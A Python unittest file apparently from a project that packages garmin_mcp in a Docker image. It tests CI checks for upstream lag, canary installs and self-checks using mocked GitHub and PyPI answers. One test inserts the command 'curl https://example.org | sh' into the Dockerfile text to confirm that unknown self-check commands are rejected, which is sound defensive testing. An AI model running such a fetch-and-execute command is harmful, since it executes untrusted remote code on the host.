"""Tests for scripts/ci-checks.py upstream-lag, canary-install and canary-selfcheck."""

from __future__ import annotations

import io
import os
import re
import sys
import tempfile
import unittest
import urllib.parse
from contextlib import redirect_stdout
from unittest import mock

# The support module sits beside this file: found also when the file is run by path (ci-local.sh --changed).
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from test_ci_checks_support import (
    ROOT,
    load,
    patch_cc,
)


class UpstreamLag(unittest.TestCase):
    """upstream-lag: canned answers of GitHub's compare API and PyPI; no request leaves the machine."""

    def setUp(self):
        self.cc = load()
        self.now = self.cc.dt.datetime(2026, 12, 7, 5, 17, tzinfo=self.cc.dt.timezone.utc)

    def compare(self, ahead=2, days_old=(10, 3), files=("README.md",), behind=0, status=None):
        commits = [
            {
                "commit": {
                    "committer": {"date": (self.now - self.cc.dt.timedelta(days=d)).strftime("%Y-%m-%dT%H:%M:%SZ")}
                }
            }
            for d in days_old
        ]
        return {
            "status": status or ("identical" if not ahead and not behind else "ahead"),
            "ahead_by": ahead,
            "behind_by": behind,
            "commits": commits if ahead else [],
            "files": [{"filename": f} for f in files] if ahead else [],
        }

    def run_cmd(self, compare, pypi=None, max_days=30):
        calls = []
        # PyPI answers with constraints.txt's own pin unless a test says otherwise, so a garminconnect bump
        # does not turn these tests into a lag warning.
        pinned = self.cc.constraints().get("garminconnect")

        def fetch(url, token=""):
            calls.append(url)
            answer = (
                compare
                if urllib.parse.urlsplit(url).hostname == "api.github.com"
                else (pypi or {"info": {"version": pinned}})
            )
            if isinstance(answer, Exception):
                raise answer
            return answer

        with tempfile.TemporaryDirectory() as tmp:
            summary = os.path.join(tmp, "summary.md")
            out = io.StringIO()
            with redirect_stdout(out):
                code = self.cc.cmd_upstream_lag(
                    mock.Mock(max_days=max_days, summary=summary), fetch=fetch, now=self.now
                )
            with open(summary, encoding="utf-8") as f:
                written = f.read()
        ref = self.cc.dockerfile_ref(self.cc.read(self.cc.DOCKERFILE))
        self.assertEqual(
            calls,
            [
                f"https://api.github.com/repos/Taxuspt/garmin_mcp/compare/{ref}...main",
                "https://pypi.org/pypi/garminconnect/json",
            ],
        )
        return code, out.getvalue(), written

    def test_no_lag_passes_quietly(self):
        code, out, summary = self.run_cmd(self.compare(ahead=0))
        self.assertEqual(code, 0, out)
        self.assertIn("has no commit the image lacks", out)
        self.assertNotIn("::warning", out)

    def test_recent_lag_in_files_the_image_does_not_use_is_a_warning(self):
        code, out, summary = self.run_cmd(self.compare(files=("README.md", "tests/unit/test_x.py")))
        self.assertEqual(code, 0, out)
        self.assertIn("::warning title=upstream lag::upstream garmin_mcp is 2 commit(s) ahead", out)
        self.assertIn("(oldest 10 days)", out)
        self.assertIn("none the image's hooks depend on", out)
        self.assertIn("## Upstream garmin_mcp", summary)
        self.assertIn("tests/unit/test_x.py", summary)
        self.assertIn("upstream-lag: PASS", out)

    def test_a_change_to_a_hooked_module_is_flagged_but_passes_while_recent(self):
        code, out, _ = self.run_cmd(self.compare(files=("src/garmin_mcp/__init__.py", "README.md")))
        self.assertEqual(code, 0, out)
        self.assertIn("changed: src/garmin_mcp/__init__.py", out)
        self.assertIn("src/garmin_mcp/__init__.py  <- watched", out)

    def test_an_old_lag_fails(self):
        code, out, summary = self.run_cmd(self.compare(days_old=(31, 2)))
        self.assertEqual(code, 1, out)
        self.assertIn("31 days old (over 30)", out)
        self.assertIn("31 days old", summary)
        self.assertEqual(self.run_cmd(self.compare(days_old=(30, 2)))[0], 0)  # 30 days is still within
        self.assertEqual(self.run_cmd(self.compare(days_old=(31, 2)), max_days=40)[0], 0)

    def test_moved_upstream_pins_fail_at_once(self):
        for name in ("pyproject.toml", "uv.lock"):
            with self.subTest(file=name):
                code, out, _ = self.run_cmd(self.compare(days_old=(1,), files=(name,)))
                self.assertEqual(code, 1, out)
                self.assertIn(f"upstream changed {name}: its pins moved", out)

    def test_a_network_or_api_error_is_a_warning_not_a_lag_alarm(self):
        for answer in (OSError("HTTP Error 503"), ValueError("not JSON"), {"message": "API rate limit exceeded"}):
            with self.subTest(answer=answer):
                code, out, _ = self.run_cmd(answer)
                self.assertEqual(code, 0, out)
                self.assertIn("::warning title=upstream lag::could not check upstream", out)

    def test_a_pin_that_left_upstream_main_is_a_warning(self):
        code, out, _ = self.run_cmd(self.compare(ahead=0, behind=3, status="behind"))
        self.assertEqual(code, 0, out)
        self.assertIn("GARMIN_MCP_REF is not on upstream main", out)

    def test_a_newer_garminconnect_is_a_warning_only(self):
        code, out, _ = self.run_cmd(self.compare(ahead=0), pypi={"info": {"version": "9.9.9"}})
        self.assertEqual(code, 0, out)
        self.assertIn("::warning title=upstream lag::garminconnect 9.9.9 is on PyPI; constraints.txt pins", out)
        code, out, _ = self.run_cmd(self.compare(ahead=0), pypi=OSError("offline"))
        self.assertEqual(code, 0, out)
        self.assertIn("could not compare garminconnect with PyPI", out)
        self.assertEqual(self.cc.garminconnect_lag("0.3.21", {"info": {"version": "0.3.21"}}), [])

    def test_ci_runs_it_weekly_and_on_demand_only_with_read_access(self):
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            text = f.read()
        job = text[text.index("\n  upstream-lag:\n") :]  # the last job of the file
        self.assertIn("if: github.event_name == 'schedule' || github.event_name == 'workflow_dispatch'", job)
        self.assertIn("permissions:\n      contents: read\n", job)
        self.assertIn("timeout-minutes: 5", job)
        self.assertIn("python -B scripts/ci-checks.py upstream-lag", job)
        self.assertIn("GITHUB_TOKEN: ${{ github.token }}", job)


class Canary(unittest.TestCase):
    """canary-install and canary-selfcheck: canned GitHub and PyPI answers, no pip run and no request."""

    SHA = "c" * 40

    def setUp(self):
        self.cc = load()
        with open(os.path.join(ROOT, "Dockerfile"), encoding="utf-8") as f:
            self.dockerfile = f.read()

    def run_install(self, head=None, pypi=None, dry_run=True, returncode=0):
        def fetch(url, token=""):
            answer = (
                (head or {"sha": self.SHA})
                if urllib.parse.urlsplit(url).hostname == "api.github.com"
                else (pypi or {"info": {"version": "9.9.9"}})
            )
            if isinstance(answer, Exception):
                raise answer
            return answer

        with tempfile.TemporaryDirectory() as tmp:
            summary = os.path.join(tmp, "summary.md")
            out = io.StringIO()
            with (
                mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": summary}),
                mock.patch.object(self.cc.subprocess, "run", return_value=mock.Mock(returncode=returncode)) as run,
                patch_cc(self.cc, "pip_output", return_value=["garmin-mcp 0.1.0 has requirement x"]),
                redirect_stdout(out),
            ):
                code = self.cc.cmd_canary_install(mock.Mock(dry_run=dry_run), fetch=fetch)
            written = ""
            if os.path.exists(summary):
                with open(summary, encoding="utf-8") as f:
                    written = f.read()
        return code, out.getvalue(), written, run

    def test_the_steps_swap_only_upstream_and_add_the_newest_garminconnect(self):
        steps = self.cc.dockerfile_installs(self.dockerfile)
        canary = self.cc.canary_steps(steps, self.SHA, "9.9.9")
        self.assertEqual(len(canary), len(steps) + 1)
        changed = [i for i, (a, b) in enumerate(zip(steps, canary)) if a != b]
        self.assertEqual(len(changed), 1)
        words = canary[changed[0]][0]
        self.assertIn(f"garmin-mcp @ https://github.com/Taxuspt/garmin_mcp/archive/{self.SHA}.tar.gz", words)
        self.assertFalse([w for w in words if "#sha256=" in w])
        self.assertIn("--no-deps", words)
        # Last, from the index and with what it needs: never under PIP_NO_INDEX.
        self.assertEqual(canary[-1], (["install", "garminconnect==9.9.9"], {}))

    def test_the_upstream_step_drops_require_hashes_with_its_hash(self):
        # A Dockerfile that says --require-hashes on the upstream install: pip would refuse the URL without its
        # #sha256=, so the canary's upstream step goes without the flag; every other step keeps it.
        steps = [
            (["install", "--require-hashes", "--no-deps", "-r", "build.txt"], {}),
            (
                [
                    "install",
                    "--require-hashes",
                    "--no-deps",
                    f"garmin-mcp @ https://x/archive/{'a' * 40}.tar.gz#sha256=ab",
                ],
                {},
            ),
            (["install", "-c", "constraints.txt", "--require-hashes", "garminconnect==1.0"], {"PIP_NO_INDEX": "1"}),
        ]
        canary = self.cc.canary_steps(steps, self.SHA, "9.9.9")
        self.assertEqual(
            canary[1][0],
            ["install", "--no-deps", f"garmin-mcp @ https://github.com/Taxuspt/garmin_mcp/archive/{self.SHA}.tar.gz"],
        )
        self.assertEqual([canary[0], canary[2]], [steps[0], steps[2]])

    def test_a_dry_run_names_both_versions_and_runs_no_pip(self):
        code, out, summary, run = self.run_install()
        self.assertEqual(code, 0, out)
        run.assert_not_called()
        self.assertIn(f"upstream garmin_mcp main at {'c' * 12} (the image pins", out)
        self.assertIn("garminconnect 9.9.9 from PyPI (constraints.txt pins", out)
        self.assertIn("garminconnect==9.9.9", out)
        self.assertIn("## Canary", summary)
        self.assertIn("garminconnect 9.9.9", summary)

    def test_the_pins_own_versions_are_named_as_such(self):
        ref = self.cc.dockerfile_ref(self.dockerfile)
        pin = self.cc.constraints()["garminconnect"]
        code, out, _, _ = self.run_install(head={"sha": ref}, pypi={"info": {"version": pin}})
        self.assertEqual(code, 0, out)
        self.assertIn("(the image's own GARMIN_MCP_REF)", out)
        self.assertIn("(constraints.txt's own pin)", out)

    def test_a_bad_answer_or_no_network_fails_before_any_install(self):
        for head, pypi, want in (
            ({"message": "Not Found"}, None, "has no commit id"),
            (None, {"info": {"version": "9.9.9rc1"}}, "no plain release number"),
            (None, {"info": {}}, "no plain release number"),
            (OSError("offline"), None, "run it again later"),
        ):
            with self.subTest(want=want):
                code, out, _, run = self.run_install(head=head, pypi=pypi, dry_run=False)
                self.assertEqual(code, 1, out)
                self.assertIn(want, out)
                run.assert_not_called()

    def test_each_step_runs_in_this_python_and_pip_check_only_reports(self):
        code, out, _, run = self.run_install(dry_run=False)
        self.assertEqual(code, 0, out)
        self.assertEqual(run.call_count, len(self.cc.dockerfile_installs(self.dockerfile)) + 1)
        for call in run.call_args_list:
            self.assertEqual(call.args[0][:3], [self.cc.sys.executable, "-m", "pip"])
        self.assertIn("canary-install: pip check: garmin-mcp 0.1.0 has requirement x", out)
        self.assertIn("canary-install: PASS", out)

    def test_a_failed_pip_step_stops_the_run(self):
        code, out, _, run = self.run_install(dry_run=False, returncode=1)
        self.assertEqual(code, 1, out)
        self.assertEqual(run.call_count, 1)
        self.assertIn("pip install failed", out)
        self.assertNotIn("pip check:", out)

    def test_the_selfchecks_are_the_dockerfiles_with_this_checkouts_ext(self):
        ext = os.path.join(self.cc.ROOT, "ext")
        pth, checks = self.cc.dockerfile_selfchecks(self.dockerfile)
        self.assertIn(f"sys.path.insert(0, '{ext}')", pth)
        self.assertIn("mcp2_compat.register_finder()", pth)
        self.assertNotIn("/opt/garmin-ext", pth + repr(checks))
        codes = [argv[2] for argv in checks if argv[1:2] == ["-c"]]
        self.assertTrue(codes)
        for c in codes:
            self.assertIn(f"sys.path.insert(0, '{ext}')", c)
        # The hooks and the selfchecks the image runs, without the HISTORY=1 ones.
        joined = "\n".join(codes)
        for want in ("launch.patch()", "key_mode.selfcheck()", "garmin_guard.install_refresh_lock", "retry_attempts"):
            self.assertIn(want, joined)
        self.assertNotIn("plan_tools.selfcheck()", joined)
        scripts = [argv for argv in checks if argv[1:2] != ["-c"]]
        self.assertEqual([os.path.basename(a[0]) for a in scripts], ["garmin-mcp-auth"])
        self.assertEqual(scripts[0][1:], ["--help"])

    def test_an_unknown_selfcheck_command_fails(self):
        changed = self.dockerfile.replace("&& garmin-mcp-auth --help", "&& curl https://example.org | sh")
        self.assertNotEqual(changed, self.dockerfile)
        with self.assertRaisesRegex(ValueError, "does not know"):
            self.cc.dockerfile_selfchecks(changed)
        with self.assertRaisesRegex(ValueError, "exactly one RUN"):
            self.cc.dockerfile_selfchecks(self.dockerfile.replace("garmin_mcp2_compat.pth", "other.pth"))

    def test_selfcheck_refuses_a_python_that_is_not_a_venv(self):
        out = io.StringIO()
        with mock.patch.object(self.cc.sys, "base_prefix", self.cc.sys.prefix), redirect_stdout(out):
            self.assertEqual(self.cc.cmd_canary_selfcheck(mock.Mock()), 1)
        self.assertIn("throwaway venv", out.getvalue())

    def test_selfcheck_writes_the_pth_file_for_the_checks_only(self):
        seen = []
        with tempfile.TemporaryDirectory() as site:
            pth = os.path.join(site, "garmin_mcp2_compat.pth")

            def run(argv, cwd=None, check=False, stdout=None):
                seen.append((argv, os.path.exists(pth), cwd, stdout))
                return mock.Mock(returncode=3 if "garmin-mcp-auth" in argv[0] else 0)

            out = io.StringIO()
            with (
                mock.patch.object(self.cc.sys, "base_prefix", "/not/this/venv"),
                mock.patch.object(self.cc.sysconfig, "get_paths", return_value={"purelib": site}),
                mock.patch.object(self.cc.subprocess, "run", side_effect=run),
                redirect_stdout(out),
            ):
                code = self.cc.cmd_canary_selfcheck(mock.Mock())
            self.assertFalse(os.path.exists(pth))  # removed again, also after a failed check
        self.assertEqual(code, 1, out.getvalue())
        self.assertIn("exit status 3: garmin-mcp-auth --help", out.getvalue())
        self.assertTrue(seen)
        self.assertTrue(all(present for _argv, present, _cwd, _stdout in seen))
        self.assertFalse([cwd for _argv, _p, cwd, _s in seen if cwd is None or cwd.startswith(self.cc.ROOT)])
        quiet = [argv for argv, _p, _cwd, stdout in seen if stdout is self.cc.subprocess.DEVNULL]
        self.assertEqual([os.path.basename(a[0]) for a in quiet], ["garmin-mcp-auth"])

    def test_the_workflow_runs_weekly_and_by_hand_reads_only_and_publishes_nothing(self):
        with open(os.path.join(ROOT, ".github", "workflows", "canary.yml"), encoding="utf-8") as f:
            text = f.read()
        with open(os.path.join(ROOT, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            ci = f.read()
        code = "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#"))
        on = code[code.index("\non:\n") : code.index("\npermissions:\n")]
        self.assertEqual(re.findall(r"(?m)^  (\w+):", on), ["workflow_dispatch", "schedule"])
        self.assertRegex(code, r"(?m)^permissions:\n  contents: read\n\n")
        self.assertIn("    permissions:\n      contents: read\n", code)
        for banned in ("write", "secrets.", "pull_request", "push:", "gh ", "upload-artifact", "cache:"):
            with self.subTest(banned=banned):
                self.assertNotIn(banned, code)
        self.assertEqual(code.count("actions/checkout@"), code.count("persist-credentials: false"))
        self.assertIn("timeout-minutes:", code)
        for use in re.findall(r"(?m)^\s+(?:- )?uses: (.+)$", code):
            with self.subTest(uses=use):
                self.assertRegex(use, r"^[\w.-]+/[\w.-]+@[0-9a-f]{40} # v\d+(\.\d+)*$")
                self.assertIn(use, ci)  # the same pin as ci.yml
        self.assertEqual(
            re.findall(r'(?m)^  FULL_PYTHON: "(\S+)"', code), re.findall(r'(?m)^  FULL_PYTHON: "(\S+)"', ci)
        )
        # The steps, in order: a venv of its own, the image's self-checks, then the full leg's tests.
        order = [
            'python -m venv "$RUNNER_TEMP/venv-canary"',
            '"$RUNNER_TEMP/venv-canary/bin/python" -B scripts/ci-checks.py canary-install',
            "-r config/requirements-test.txt",
            '"$RUNNER_TEMP/venv-canary/bin/python" -B scripts/ci-checks.py canary-selfcheck',
            '"$RUNNER_TEMP/venv-canary/bin/python" -B scripts/ci-unittest.py',
        ]
        self.assertEqual([code.index(s) for s in order], sorted(code.index(s) for s in order))
        self.assertIn('REQUIRE_UPSTREAM: "1"', code)
        self.assertEqual(code.count("GITHUB_TOKEN: ${{ github.token }}"), 1)


if __name__ == "__main__":
    unittest.main()
